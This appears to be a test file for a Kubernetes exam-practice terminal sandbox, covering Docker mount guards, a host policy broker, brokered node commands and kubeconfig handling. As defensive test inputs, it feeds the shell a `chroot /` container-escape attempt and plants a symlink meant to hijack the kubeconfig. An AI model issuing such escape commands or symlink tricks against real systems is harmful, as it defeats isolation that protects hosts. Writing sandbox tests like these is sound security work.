  const hostKc = join(kcDir, 'kc.yaml');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const fakeDockerRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: `${kindestImage}\n`, stderr: '' };
      }
      if (args[0] === 'inspect' && args[2] === '{{.State.Running}}') {
        return { code: 0, stdout: 'true\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') {
        return { code: 0, stdout: 'net-id\n', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const policyEvents: Array<{ command: string; code: string; source: string }> = [];
  const mgr = new TerminalSandboxManager({
    runner: fakeDockerRunner,
    env: { CKA_TERMINAL_SANDBOX_MODE: 'container' },
  });

  const launch = await mgr.prepareLaunch({
    sessionId: 'sess-live-broker-e2e',
    clusterName: 'cka-livee2e',
    kubeconfig: hostKc,
    workspaceSubpath: 'lab-08-node-drain-and-cordon',
    isAdminOverrideActive: () => false,
    onPolicyEvent: (ev) => {
      policyEvents.push({ command: ev.command, code: ev.decision.code, source: ev.source });
    },
  });

  // Swap only the synthetic `--network <name>` to `--network none` so this test
  // runs without needing a live kind cluster while executing 100% of the real
  // `buildSandboxDockerRunArgs` mounts (including broker.sock!), UID/GID, --read-only,
  // --cap-drop=ALL, --security-opt=no-new-privileges, and SANDBOX_MOUNT_GUARD_SCRIPT!
  const liveArgs = [...launch.args];
  const netIdx = liveArgs.indexOf('--network');
  assert.ok(netIdx >= 0);
  liveArgs[netIdx + 1] = 'none';

  const pty = await createPty({
    shell: 'docker',
    args: liveArgs,
    env: {
      PATH: process.env.PATH ?? '/usr/local/bin:/usr/bin:/bin',
      HOME: launch.artifactDir,
      TERM: 'xterm-256color',
      LANG: 'C.UTF-8',
      ...(process.env.DOCKER_HOST ? { DOCKER_HOST: process.env.DOCKER_HOST } : {}),
    },
    cwd: launch.artifactDir,
  });

  const chunks: string[] = [];
  let exited = false;
  let exitCode = -1;
  pty.onData((chunk) => chunks.push(chunk));
  pty.onExit((ev) => {
    exited = true;
    exitCode = ev.exitCode;
  });
  const cleanOutput = () => stripAnsiCodes(chunks.join(''));

  try {
    // 1. Container passes exit-78 mount integrity guard and lands in /workspace/lab-08-node-drain-and-cordon
    await waitFor(
      () => cleanOutput().includes('learner@cka-sandbox:~/lab-08-node-drain-and-cordon$ '),
      20_000,
    );
    assert.equal(cleanOutput().includes('is a directory'), false);
    assert.equal(cleanOutput().includes('mount integrity check failed'), false);

    // 2. Allowed command runs cleanly via live broker `/policy-check`
    pty.write('printf "LIVE_%s=%s\\n" "OK" "$PWD"\n');
    await waitFor(
      () => cleanOutput().includes('LIVE_OK=/workspace/lab-08-node-drain-and-cordon'),
      10_000,
    );

    // 3. Policy-blocked command (`chroot /`) triggers real container -> host Unix socket `/policy-check`
    pty.write('chroot /\n');
    await waitFor(
      () =>
        policyEvents.some((e) => e.code === 'CONTAINER_OR_HOST_ESCAPE') &&
        cleanOutput().includes('CONTAINER_OR_HOST_ESCAPE'),
      10_000,
    );
    assert.ok(
      policyEvents.some((e) => e.code === 'CONTAINER_OR_HOST_ESCAPE' && e.source === 'debug_trap'),
      `Host TerminalSessionBroker must receive /policy-check over mounted broker.sock; got=${JSON.stringify(policyEvents)}`,
    );

    // 4. Mid-session lab switch updates cwd & prompt cleanly
    pty.write("\x15__cka_switch_lab 'lab-07-statefulset-deployment'\n");
    await waitFor(
      () => cleanOutput().includes('learner@cka-sandbox:~/lab-07-statefulset-deployment$ '),
      10_000,
    );
    pty.write('printf "LIVE_SW=%s\\n" "$PWD"\n');
    await waitFor(
      () => cleanOutput().includes('LIVE_SW=/workspace/lab-07-statefulset-deployment'),
      8_000,
    );

    pty.write('exit\n');
    await waitFor(() => exited, 8_000);
    assert.equal(exitCode, 0);
  } finally {
    pty.kill();
    await mgr.close();
    rmSync(kcDir, { recursive: true, force: true });
  }
});

test('Live Docker broker E2E: manifest rm/ls/cat/tee survives slow exec, reconnect, and lab switch', { timeout: 180_000 }, async (t) => {
  if (process.env.CKA_RUN_REAL_BROKER_E2E !== '1') {
    t.skip('set CKA_RUN_REAL_BROKER_E2E=1 to run the isolated real-broker Docker regression');
    return;
  }
  let kindestImage: string | undefined;
  let runningControlPlane: string | undefined;
  try {
    const images = execFileSync('docker', ['images', '--format', '{{.Repository}}:{{.Tag}}'], { encoding: 'utf8' });
    kindestImage = images.split(/\r?\n/).map((line) => line.trim()).find((line) => /^kindest\/node:[^\s<>]+$/.test(line));
    const containers = execFileSync('docker', ['ps', '--format', '{{.Names}}'], { encoding: 'utf8' });
    runningControlPlane = containers.split(/\r?\n/).map((line) => line.trim()).find((line) => /-control-plane$/.test(line));
  } catch {
    // Skip below when Docker is unavailable; this is intentionally a real-host
    // regression and must not turn hermetic CI into an implicit Docker test.
  }
  const hostKubeconfig = process.env.KUBECONFIG?.split(':')[0] ?? join(process.env.HOME ?? '', '.kube', 'config');
  if (!kindestImage || !runningControlPlane || !existsSync(hostKubeconfig)) {
    t.skip('Docker, a running kind control-plane, and a host kubeconfig are required');
    return;
  }

  const suffix = '-control-plane';
  const clusterName = runningControlPlane.endsWith(suffix)
    ? runningControlPlane.slice(0, -suffix.length)
    : '';
  if (!/^[a-z0-9][a-z0-9-]{0,62}$/.test(clusterName)) {
    t.skip('running kind control-plane name is not a safe cluster name');
    return;
  }

  const sessionId = `sess-live-broker-${randomBytes(8).toString('hex')}`;
  const policyEvents: Array<{ command: string; source: string; code: string }> = [];
  const manager = new TerminalSandboxManager({
    env: {
      ...process.env,
      CKA_TERMINAL_SANDBOX_MODE: 'container',
      CKA_TERMINAL_SANDBOX_IMAGE: kindestImage,
    },
  });
  let launch: Awaited<ReturnType<TerminalSandboxManager['prepareLaunch']>> | null = null;
  let pty: PtyProcessLike | null = null;
  let chunks: string[] = [];
  let exited = false;

  const start = async (workspaceSubpath: string): Promise<void> => {
    launch = await manager.prepareLaunch({
      sessionId,
      clusterName,
      kubeconfig: hostKubeconfig,
      workspaceSubpath,
      isAdminOverrideActive: () => false,
      onPolicyEvent: (event) => policyEvents.push({ command: event.command, source: event.source, code: event.decision.code }),
    });
    const created = await launch.createContainer?.();
    assert.ok(created, 'real manager launch must create a Docker container');
    chunks = [];
    exited = false;
    pty = await createPty({ shell: launch.shell, args: created.startArgs, env: launch.env, cwd: launch.cwd });
    pty.onData((chunk) => chunks.push(chunk));
    pty.onExit(() => { exited = true; });
    await waitFor(() => stripAnsiCodes(chunks.join('')).includes(`learner@cka-sandbox:~/${workspaceSubpath}$ `), 25_000);
  };
  const run = async (command: string, marker: string): Promise<string> => {
    assert.ok(pty, 'PTY must be active');
    pty.write(`${command}\nprintf '%s\\n' '${marker}'\n`);
    // The PTY echoes the submitted command, so waiting for a bare marker can
    // return before the command executes. Match a standalone output line.
    await waitFor(() => new RegExp(`(?:^|[\\r\\n])${marker}(?:[\\r\\n]|$)`).test(stripAnsiCodes(chunks.join(''))), 25_000);
    return stripAnsiCodes(chunks.join(''));
  };

  try {
    await start('lab-10-static-pod');
    // Exercise the exact workstation DEBUG -> cka_ssh -> broker path from the
    // lab subpath, ~/.kube, and /workspace. No token or stdin bytes are logged.
    await run("printf 'broker-manifest\\n' | cka_ssh control-plane \"tee /etc/kubernetes/manifests/cka-wave1.yaml\"", 'E2E_TEE_1');
    assert.match(await run('cka_ssh control-plane "cat /etc/kubernetes/manifests/cka-wave1.yaml"', 'E2E_CAT_1'), /broker-manifest/);
    assert.match(await run('cka_ssh control-plane "ls -l /etc/kubernetes/manifests/cka-wave1.yaml"', 'E2E_LS_1'), /cka-wave1\.yaml/);
    await run('cd ~/.kube', 'E2E_HOME');
    await run('cd /workspace', 'E2E_WORKSPACE');
    const removed = await run('cka_ssh control-plane "rm -f /etc/kubernetes/manifests/cka-wave1.yaml"', 'E2E_RM');
    assert.doesNotMatch(removed, /broker request failed|lab node broker unavailable/);

    // A remote command that outlives the body-idle window must still return.
    const slowExec = await run('cka_ssh control-plane "sleep 6 && echo E2E_SLOW_REMOTE"', 'E2E_SLOW');
    assert.match(slowExec, /E2E_SLOW_REMOTE/);
    assert.doesNotMatch(slowExec, /broker request failed|lab node broker unavailable|cka-policy: command blocked/);
    const reconnectPty = pty as unknown as PtyProcessLike;
    reconnectPty.kill();
    await waitFor(() => exited, 10_000);
    const reconnectLaunch = launch as unknown as Awaited<ReturnType<TerminalSandboxManager['prepareLaunch']>>;
    await reconnectLaunch.cleanupContainerOnly();
    launch = null;

    // Reconnect through the same manager/session and switch to another lab
    // subpath before repeating the manifest broker flow.
    await start('lab-11-node-filesystem');
    await run("printf 'broker-manifest-2\\n' | cka_ssh control-plane \"tee /etc/kubernetes/manifests/cka-wave1.yaml\"", 'E2E_TEE_2');
    assert.match(await run('cka_ssh control-plane "cat /etc/kubernetes/manifests/cka-wave1.yaml"', 'E2E_CAT_2'), /broker-manifest-2/);
    assert.equal(policyEvents.some((event) => event.command.includes(launch!.broker.token)), false);
    assert.equal(policyEvents.some((event) => event.command.includes('broker-manifest')), false);
    assert.equal(policyEvents.length, 0, 'safe manifest broker flow must emit no policy events');
  } finally {
    const finalPty = pty as PtyProcessLike | null;
    if (finalPty && !exited) finalPty.kill();
    const finalLaunch = launch as unknown as Awaited<ReturnType<TerminalSandboxManager['prepareLaunch']>> | null;
    if (finalLaunch) await finalLaunch.cleanupContainerOnly().catch(() => {});
    await manager.close();
  }
});

test('SBXKC-01: exercise labs and mock exams copy read-only kubeconfig to writable 0600 $HOME/.kube/config while preserving :ro mount and symlink guards', () => {
  // 1. Container run args still mount /etc/cka-sandbox/kubeconfig :ro (TSB-EDGE-01 + SANDBOX_MOUNT_GUARD_SCRIPT)
  const runArgs = buildSandboxDockerRunArgs({
    sessionId: 'sess-kc-ro',
    clusterName: 'cka-kcro01',
    image: 'kindest/node:v1.31.4',
    networkName: 'cka-sbx-net-kcro01',
    sandboxKubeconfigPath: '/tmp/sbx/kubeconfig',
    rcFilePath: '/tmp/sbx/bashrc',
    denyShimDir: '/tmp/sbx/bin',
    hostBrokerSocket: '/tmp/sbx/broker/broker.sock',
    uid: 1001,
    gid: 1001,
  });
  assert.ok(
    runArgs.includes(`type=bind,source=/tmp/sbx/kubeconfig,target=${SANDBOX_CONTAINER_KUBECONFIG},readonly`),
  );
  assert.equal(runArgs[runArgs.length - 1], SANDBOX_MOUNT_GUARD_SCRIPT);

  // 2. Host-side grader/setup scripts and node contexts must NOT emit $HOME/.kube/config copy logic
  const graderRc = examShellBootstrap({
    clusterName: 'cka-kcro01',
    kubeconfig: '/tmp/grader.kubeconfig',
  });
  assert.equal(graderRc.includes('$HOME/.kube/config'), false);
  const nodeRc = examShellBootstrap({
    clusterName: 'cka-kcro01',
    kubeconfig: '/etc/kubernetes/admin.conf',
    sandboxBroker: {
      socketPath: SANDBOX_CONTAINER_BROKER_SOCKET,
      token: 'tok-node-kc',
      context: 'node',
    },
  });
  assert.equal(nodeRc.includes('$HOME/.kube/config'), false);

  // 3. Both exercise lab and mock exam interactive workstation shells copy :ro kubeconfig
  //    to writable 0600 $HOME/.kube/config before DEBUG trap, preserve edits across
  //    re-source & nested bash -i, and never follow symlinks.
  const cases = [
    { label: 'exercise-lab', initialWorkspaceSubpath: 'lab-01-pod-basics', emptyTarget: true },
    { label: 'mock-exam', initialWorkspaceSubpath: 'mock-exam/mock-1-20261221-120000', emptyTarget: false },
  ];

  for (const tc of cases) {
    const workDir = mkdtempSync(join(tmpdir(), `cka-kc-${tc.label}-`));
    try {
      const roKcDir = join(workDir, 'ro');
      const homeDir = join(workDir, 'home');
      mkdirSync(roKcDir, { mode: 0o700 });
      mkdirSync(homeDir, { mode: 0o700 });

      const roKcPath = join(roKcDir, 'kubeconfig');
      writeFileSync(roKcPath, SAMPLE_HOST_KUBECONFIG, { encoding: 'utf8', mode: 0o444 });
      chmodSync(roKcPath, 0o444);

      const rcPath = join(workDir, 'bashrc');
      const rcContent = examShellBootstrap({
        clusterName: 'cka-kcro01',
        kubeconfig: roKcPath,
        rcFilePath: rcPath,
        initialWorkspaceSubpath: tc.initialWorkspaceSubpath,
        sandboxBroker: {
          socketPath: join(workDir, 'missing.sock'),
          token: 'tok-kc-test',
          context: 'workstation',
        },
      });

      const extdebugIdx = rcContent.indexOf('shopt -s extdebug');
      const trapIdx = rcContent.indexOf("trap '__cka_policy_debug");
      const copyIdx = rcContent.indexOf('"$HOME/.kube/config"');
      assert.ok(copyIdx > 0 && copyIdx < extdebugIdx && copyIdx < trapIdx, `${tc.label}: copy block must run before extdebug/DEBUG trap`);
      assert.ok(rcContent.includes('[ ! -L "$HOME/.kube" ] && [ ! -L "$HOME/.kube/config" ]'), `${tc.label}: copy block must guard against symlinks`);

      writeFileSync(rcPath, `${rcContent}\n`, { encoding: 'utf8', mode: 0o600 });

      const baseEnv = {
        PATH: '/usr/local/bin:/usr/bin:/bin',
        HOME: homeDir,
        TERM: 'xterm-256color',
        LANG: 'C.UTF-8',
        KUBECONFIG: roKcPath,
        CKA_CLUSTER: 'cka-kcro01',
        ETCDCTL_API: '3',
      };

      // An empty restored target must be repopulated from the mounted source;
      // the other case exercises a genuinely missing target.
      if (tc.emptyTarget) {
        mkdirSync(join(homeDir, '.kube'), { recursive: true, mode: 0o700 });
        writeFileSync(join(homeDir, '.kube', 'config'), '', { encoding: 'utf8', mode: 0o600 });
      }

      // Simulate `kn exercise-01` creating a lock file + modifying $HOME/.kube/config,
      // then re-sourcing ~/.bashrc and launching a nested bash -i subshell.
      const out = execFileSync(
        '/bin/bash',
        [
          '-c',
          [
            `source ${JSON.stringify(rcPath)}`,
            'printf "KC1=%s\\n" "$KUBECONFIG"',
            'test -w "$KUBECONFIG" && printf "WRITABLE=1\\n"',
            'touch "$KUBECONFIG.lock" && rm -f "$KUBECONFIG.lock"',
            'printf "# namespace: exercise-01\\n" >> "$KUBECONFIG"',
            `source ${JSON.stringify(rcPath)}`,
            'printf "KC2=%s\\n" "$KUBECONFIG"',
            'printf "PERSIST=%s\\n" "$(grep -c \'# namespace: exercise-01\' "$KUBECONFIG")"',
            ': > "$KUBECONFIG"',
            '__cka_materialize_kubeconfig',
            'test -s "$KUBECONFIG" && printf "RESTORED=1\\n"',
            'bash --rcfile "$HOME/.bashrc" -c \'printf "KC3=%s\\n" "$KUBECONFIG"\'',
          ].join('\n'),
        ],
        { env: baseEnv, encoding: 'utf8' },
      );

      const expectedKc = join(homeDir, '.kube', 'config');
      assert.ok(out.includes(`KC1=${expectedKc}`), `${tc.label}: KUBECONFIG must point to $HOME/.kube/config (got: ${out})`);
      assert.ok(out.includes('WRITABLE=1'), `${tc.label}: $HOME/.kube/config must be writable`);
      assert.ok(out.includes(`KC2=${expectedKc}`), `${tc.label}: re-sourcing must keep KUBECONFIG at $HOME/.kube/config`);
      assert.ok(out.includes('PERSIST=1'), `${tc.label}: re-sourcing must preserve a non-empty learner edit`);
      assert.ok(out.includes('RESTORED=1'), `${tc.label}: empty target must be rematerialized from the read-only source`);
      assert.ok(out.includes(`KC3=${expectedKc}`), `${tc.label}: nested bash must keep KUBECONFIG at $HOME/.kube/config`);
      assert.equal(statSync(expectedKc).mode & 0o777, 0o600, `${tc.label}: $HOME/.kube/config must have mode 0600`);
      assert.ok(readFileSync(expectedKc, 'utf8').includes('current-context:'), `${tc.label}: rematerialized kubeconfig must remain readable and active`);
      assert.equal(readFileSync(roKcPath, 'utf8'), SAMPLE_HOST_KUBECONFIG, `${tc.label}: source :ro kubeconfig must remain untouched`);

      // Symlink guard: pre-existing $HOME/.kube/config symlink must not be overwritten or exported
      const symHome = join(workDir, 'sym-home');
      const victimPath = join(workDir, 'victim.txt');
      writeFileSync(victimPath, 'DO_NOT_OVERWRITE', 'utf8');
      mkdirSync(join(symHome, '.kube'), { recursive: true, mode: 0o700 });
      symlinkSync(victimPath, join(symHome, '.kube', 'config'));

      const symOut = execFileSync(
        '/bin/bash',
        ['-c', `source ${JSON.stringify(rcPath)}; printf "SYMKC=%s\\n" "$KUBECONFIG"`],
        { env: { ...baseEnv, HOME: symHome }, encoding: 'utf8' },
      );
      assert.ok(symOut.includes(`SYMKC=${roKcPath}`), `${tc.label}: symlinked $HOME/.kube/config must not hijack KUBECONFIG`);
      assert.equal(readFileSync(victimPath, 'utf8'), 'DO_NOT_OVERWRITE', `${tc.label}: symlink target must remain untouched`);
    } finally {
      rmSync(workDir, { recursive: true, force: true });
    }
  }
});
